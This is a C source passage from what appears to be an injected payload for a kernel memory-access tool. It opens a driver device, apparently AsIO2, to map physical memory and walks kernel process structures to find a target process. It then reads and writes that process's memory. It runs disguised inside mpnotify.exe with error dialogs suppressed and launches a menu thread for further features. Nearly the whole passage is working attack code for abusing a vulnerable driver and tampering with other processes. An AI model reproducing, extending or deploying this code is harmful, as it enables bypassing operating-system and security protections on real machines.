        mem_set(&un, 0, sizeof(un));
        p_RtlInitUnicodeString(&un, dev);
        OBJATTR64 oa;
        mem_set(&oa, 0, sizeof(oa));
        oa.Length = 0x30;
        oa.Attributes = 0x40;
        oa.ObjectName = (u64)&un;
        u32 iosb[2];
        u64 handle = 0;
        NTSTATUS st = p_NtOpenFile(&handle,
                                   0x0012019Fu /* FILE_GENERIC_READ|WRITE */,
                                   &oa, iosb,
                                   0x3 /* FILE_SHARE_READ|WRITE */,
                                   0x60 /* SYNCHRONOUS_IO_NONALERT|NON_DIRECTORY */);
        if (st < 0 || handle == 0) {
            prm->out_read_crc = (u32)st;   /* exact failure status */
            payload_fail(prm, ROBRUN_STATUS_NO_DEVICE);
            return;
        }
        g_device = handle;
    }
    prm->out_status = 120;

    /* 4. engine context + kernel bootstrap (build-independent) */
    engine_ctx_init(&g_ctx);
    g_ops.user = 0;
    g_ops.map = w32_map;
    g_ops.unmap = w32_unmap;
    g_ops.view_copy = w32_view_copy;
    g_ctx.device = g_device;
    g_ctx.phys_upper = g_ram_upper;

    if (prm->nt_base == 0 || prm->psi_rva == 0) {
        payload_fail(prm, ROBRUN_STATUS_NO_SELF);
        return;
    }

    /* 4a. Bootstrap through a temporary section window. Once the host CR3 is
       known, this is replaced by ARTIC's VAD-free 1 GiB-page identity map. */
    {
        u64 win = g_ram_upper;
        if (win > 0x200000000ull) win = 0x200000000ull;   /* cap: 8 GiB view
            (32-bit-tiny quota charge; the 64 GiB view underflows quotas) */
        if (engine_setup_identity_map(&g_ctx, &g_ops, 0, win) != ENGINE_OK) {
            payload_fail(prm, ROBRUN_STATUS_NO_IDENTITY);
            return;
        }
    }
    prm->out_identity_va = g_ctx.identity_va;
    prm->out_status = 124;

    /* 4b. ARTIC low-stub bootstrap: find the System CR3 in [0, 0x90000). */
    g_sys_cr3 = find_system_cr3_low_stub(&g_ctx, &g_ops,
                                         prm->nt_base, prm->psi_rva);
    if (!g_sys_cr3 || !g_sys_eproc) {
        payload_fail(prm, ROBRUN_STATUS_NO_SELF);
        return;
    }
    g_off_dtb = EPROC_DTB;
    g_off_pid = EPROC_PID;
    g_off_links = EPROC_LINKS;
    g_off_name = EPROC_NAME;
    prm->out_status = 130;

    {
        static u64 rb[32], rs[32];
        int nr = get_true_mm_runs(&g_ctx, &g_ops, prm->nt_base, prm->psi_rva,
                                  prm->ram_upper, rb, rs, 32);
        if (g_prm) g_prm->out_dbg[46] = (u8)(nr > 0 ? nr : 0);
        /* The payload records the run count it actually used: >ENGINE_MAX_RANGES
           means the identity fast path stops covering all of RAM. */
        fdiag_set_mm_runs((uint32_t)(nr > 0 ? nr : 0));
        if (nr > 0) {
            u64 max_pa = 0;
            g_ctx.range_count = 0;
            for (int i = 0; i < nr && i < ENGINE_MAX_RANGES; i++) {
                g_ctx.ranges[g_ctx.range_count].base = rb[i];
                g_ctx.ranges[g_ctx.range_count].size = rs[i];
                if (rb[i] + rs[i] > max_pa)
                    max_pa = rb[i] + rs[i];
                g_ctx.range_count++;
            }
            if (max_pa > g_ram_upper) {
                g_ram_upper = max_pa;
                g_ctx.phys_upper = max_pa;
            }
        }
    }
    prm->out_status = 140;

    /* 5. find the host by pid and the target through ActiveProcessLinks.
       Find self_dtb first and install the 1 GiB identity page map IMMEDIATELY
       so that validating the target's PEB/ImageBase at physical addresses >8 GiB
       never needs temporary AsIO2 section mappings. */
    u64 self_dtb = 0, self_eproc = 0;
    int self_found = walk_processes(&g_ctx, &g_ops, prm->host_pid,
                                    0xFFFFFFFFu, L"mpnotify.exe",
                                    &self_eproc, &self_dtb,
                                    0, 0, 0, 0, 0);
    if (!(self_found & 1) || !self_dtb) {
        payload_fail(prm, ROBRUN_STATUS_NO_SELF);
        return;
    }

    u64 bootstrap_va = g_ctx.identity_va;
    u64 bootstrap_handle = g_ctx.identity_handle;
    u64 bootstrap_object = g_ctx.identity_object;
    if (engine_install_identity_page_map(&g_ctx, &g_ops, self_dtb) != ENGINE_OK) {
        g_ops.unmap(g_ops.user, bootstrap_handle, bootstrap_va, bootstrap_object);
        p_NtClose(g_device);
        g_device = 0;
        payload_fail(prm, ROBRUN_STATUS_NO_IDENTITY);
        return;
    }
    prm->out_identity_va = g_ctx.identity_va;
    prm->out_self_cr3 = self_dtb;

    /* 6. identity window already live — verify it against a temp map */
    prm->out_status = 160;
    /* verify the identity window: PML4[0x1FF] (kernel-image entry, always
       nonzero) must read back identically through the window and a temp map */
    {
        u64 t0 = 0, w0 = 0;
        u64 saved = g_ctx.identity_va;
        g_ctx.identity_va = 0;
        engine_phys_copy(&g_ctx, &g_ops, self_dtb + 0xFF8, &t0, 8, 0);
        g_ctx.identity_va = saved;
        engine_phys_copy(&g_ctx, &g_ops, self_dtb + 0xFF8, &w0, 8, 0);
        mem_copy((u8*)prm->out_written, &t0, 8);
        mem_copy((u8*)prm->out_written + 8, &w0, 8);
        if (t0 == 0 || w0 != t0) {
            g_ops.unmap(g_ops.user, bootstrap_handle, bootstrap_va, bootstrap_object);
            p_NtClose(g_device);
            g_device = 0;
            g_ctx.device = (u64)-1;
            payload_fail(prm, ROBRUN_STATUS_READ_FAIL);
            return;
        }
    }
    g_ops.unmap(g_ops.user, bootstrap_handle, bootstrap_va, bootstrap_object);
    p_NtClose(g_device);
    g_device = 0;
    g_ctx.device = (u64)-1;
    g_params = prm;

    if (!prm->target_pid) {
        u32 newest_pid = find_newest_target_pid(prm->target_name, 0, 0);
        if (newest_pid) prm->target_pid = newest_pid;
    }

    u64 tgt_dtb = 0, tgt_eproc = 0, tgt_base = 0, tgt_peb = 0;
    u32 found_tgt_pid = 0;
    int processes = walk_processes(&g_ctx, &g_ops, 0,
                                   prm->target_pid, prm->target_name,
                                   0, 0,
                                   &tgt_eproc, &tgt_dtb, &tgt_base, &tgt_peb,
                                   &found_tgt_pid);
    if (!(processes & 2) || !tgt_dtb) {
        payload_fail(prm, ROBRUN_STATUS_NO_TARGET);
        return;
    }
    if (!prm->target_pid && found_tgt_pid)
        prm->target_pid = found_tgt_pid;
    if (tgt_peb) {
        prm->reserved4 = (u32)tgt_peb;
        prm->reserved3 = (u32)(tgt_peb >> 32);
    }
    prm->out_status = 150;
    g_tgt_cr3 = tgt_dtb;
    /* ARTIC's context-level PML4 cache belongs to the current target. */
    g_ctx.pml4_base2 = tgt_dtb;
    if (engine_phys_copy(&g_ctx, &g_ops, tgt_dtb,
                         g_ctx.cached_pml4, 0x1000, 0) != ENGINE_OK) {
        payload_fail(prm, ROBRUN_STATUS_READ_FAIL);
        return;
    }
    g_ctx.generation++;

    g_marker_va = prm->marker_va;
    g_marker_size = prm->marker_size;
    g_write_tick = prm->write_tick;
    prm->out_target_cr3 = tgt_dtb;
    prm->out_target_eproc = tgt_eproc;
    prm->out_target_base = tgt_base;

    /* 7. read the planted pattern from the target */
    engine_cache_init(&g_cache);
    g_cache.cr3 = tgt_dtb;
    g_cache.generation = g_ctx.generation;

    mem_set(pattern, 0, sizeof(pattern));
    {
        int have_marker = prm->marker_va != 0 && prm->marker_size != 0;
        int rc = have_marker ? ENGINE_ERR_NOTPRES : ENGINE_OK;
        for (int attempt = 0; have_marker && attempt < 5 && rc != ENGINE_OK; attempt++) {
            u64 mpa = 0;
            int wv = walk_validated(&g_ctx, &g_ops, tgt_dtb, prm->marker_va, &mpa);
            if (g_prm) {
                g_prm->out_dbg[0] = 0xE1;
                g_prm->out_dbg[1] = (u8)(attempt * 16 + (wv ? 1 : 0));
                if (wv) mem_copy((u8*)g_prm->out_dbg + 2, &mpa, 8);
            }
            if (wv && mpa) {
                rc = engine_phys_copy(&g_ctx, &g_ops, mpa, pattern,
                                      prm->marker_size, 0);
                if (g_prm) g_prm->out_dbg[10] = (u8)(-rc);
                if (rc != ENGINE_OK) {
                    u64 sv = g_ctx.identity_va;
                    g_ctx.identity_va = 0;
                    rc = engine_phys_copy(&g_ctx, &g_ops, mpa, pattern,
                                          prm->marker_size, 0);
                    g_ctx.identity_va = sv;
                    if (g_prm) g_prm->out_dbg[11] = (u8)(-rc);
                }
            }
        }
        if (rc != ENGINE_OK) {
            /* breadcrumb: engine error code + walk stage (byte 39) */
            if (g_prm) {
                mem_copy((u8*)g_prm->out_pattern + 32, &engine_last_pml4e, 8);
                u32 ws = (u32)engine_last_walk_stage;
                mem_copy((u8*)g_prm->out_pattern + 40 - 4, &ws, 4);
                g_prm->out_pattern[39] = (u8)(-rc);
                if (engine_last_pml4_page) {
                    u64 idx = (prm->marker_va >> 39) & 0x1FF;
                    /* window view: entries 0-1 and the marker's PML4E */
                    mem_copy((u8*)g_prm->out_written, engine_last_pml4_page, 16);
                    mem_copy((u8*)g_prm->out_written + 16,
                             (u8*)engine_last_pml4_page + 8 * idx, 8);
                    /* temp-map ground truth of the same page */
                    u64 saved2 = g_ctx.identity_va;
                    g_ctx.identity_va = 0;
                    u8 tmp[24];
                    mem_set(tmp, 0, sizeof(tmp));
                    engine_phys_copy(&g_ctx, &g_ops, engine_last_cr3,
                                     tmp, 16, 0);
                    engine_phys_copy(&g_ctx, &g_ops,
                                     engine_last_cr3 + 8 * idx,
                                     tmp + 16, 8, 0);
                    g_ctx.identity_va = saved2;
                    mem_copy((u8*)g_prm->out_written + 24, tmp, 24);
                }
            }
            payload_fail(prm, ROBRUN_STATUS_READ_FAIL);
            return;
        }
    }
    if (prm->marker_va && prm->marker_size) {
        mem_copy(prm->out_pattern, pattern, 64);
        prm->out_read_crc = crc32_buf(pattern, prm->marker_size);
    } else {
        prm->out_read_crc = 0;
    }
    prm->out_status = 170;

    /* 8. write demo: tick repeated across the marker buffer */
    if ((prm->flags & 1) && prm->marker_va && prm->marker_size) {
        mem_set(written, 0, sizeof(written));
        for (u32 i = 0; i < prm->marker_size && i < 64; i += 8)
            mem_copy(written + i, &prm->write_tick, 8);
        if (engine_mem_access(&g_ctx, &g_ops, &g_cache, tgt_dtb, prm->marker_va,
                              written, prm->marker_size, 1) != ENGINE_OK) {
            payload_fail(prm, ROBRUN_STATUS_WRITE_FAIL);
            return;
        }
        mem_copy(prm->out_written, written, 64);
    }

    prm->out_ioctl_pairs = g_ioctl_pairs;
    g_target_bound = 1;
    prm->out_target_active = 1;
    prm->out_status = ROBRUN_STATUS_OK;
    prm->out_done = 1;
    if (!g_gui_started) {
        g_gui_started = 1;
        gui_start(pe_export_by_hash, fnv1a_lower);   /* menu thread keeps the host alive */
    }
}

int rr_read(u64 cr3, u64 va, void* buf, u64 len) {
    return engine_mem_access(&g_ctx, &g_ops, &g_cache, cr3, va, buf, len, 0);
}
int rr_write(u64 cr3, u64 va, const void* buf, u64 len) {
    return engine_mem_access(&g_ctx, &g_ops, &g_cache, cr3, va, (void*)buf, len, 1);
}
#include "gui.c"
#include "features.c"

/* thread entry — the params block lives in the .params section, filled by
   the loader before the thread starts */
void PayloadEntry(void* unused) {
    (void)unused;
    g_prm = &g_params_block;
    robrun_params* prm = (robrun_params*)&g_params_block;
    prm->out_status = 101;                 /* entry reached */
    if (prm->magic != ROBRUN_PARAMS_MAGIC || prm->api_version != ROBRUN_PARAMS_VERSION)
        return;
    prm->out_status = 102;                 /* params valid */
    payload_body(prm);
}

__declspec(dllimport) unsigned int __stdcall SetErrorMode(unsigned int mode);
extern __declspec(dllimport) void __stdcall Sleep(unsigned long milliseconds);

#undef main
int main(int argc, char** argv, char** envp) {
    (void)argc; (void)argv; (void)envp;
    /* SEM_FAILCRITICALERRORS (0x01) | SEM_NOGPFAULTERRORBOX (0x02) | SEM_NOOPENFILEERRORBOX (0x8000):
       suppress the Windows "Windows NT Multiple Provider Notification Application has stopped working"
       WER dialog inside mpnotify.exe */
    SetErrorMode(0x8003u);
    PayloadEntry((void*)0);
    for (;;) Sleep(0xFFFFFFFFu);
}
